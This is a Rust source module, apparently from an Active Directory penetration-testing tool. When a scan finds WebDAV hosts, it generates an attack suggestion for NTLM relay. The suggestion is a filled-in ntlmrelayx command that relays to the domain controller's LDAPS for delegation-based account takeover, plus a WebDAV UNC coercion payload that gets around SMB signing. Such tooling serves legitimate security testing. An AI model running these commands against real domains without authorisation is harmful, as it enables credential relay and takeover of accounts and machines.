use super::*;

pub(super) fn append(result: &ScanResult, dc: &str, suggestions: &mut Vec<AttackSuggestion>) {
    // WebDAV/WebClient service - NTLM relay without Responder
    if !result.webdav_hosts.is_empty() {
        let host = &result.webdav_hosts[0];
        suggestions.push(AttackSuggestion {
            id:       "webdav-relay",
            title:    "WebDAV service - NTLM relay via webdav:// UNC path",
            severity: "HIGH",
            tool:     "ntlmrelayx / Responder",
            command:  format!(
                "# Step 1: relay to LDAP(S) for RBCD or account takeover\nimpacket-ntlmrelayx -t ldaps://{dc} -wh {host} --delegate-access\n\
                 # Step 2: coerce auth via WebDAV UNC (no Responder needed)\n# payload: \\\\{host}@80\\share  -> machine account authenticates",
                dc = dc, host = host
            ),
            why:      format!(
                "WebDAV (WebClient) running on {} - machines resolve \\\\host@80\\share UNC paths over HTTP, bypassing SMB signing enforcement",
                host
            ),
        });
    }
}
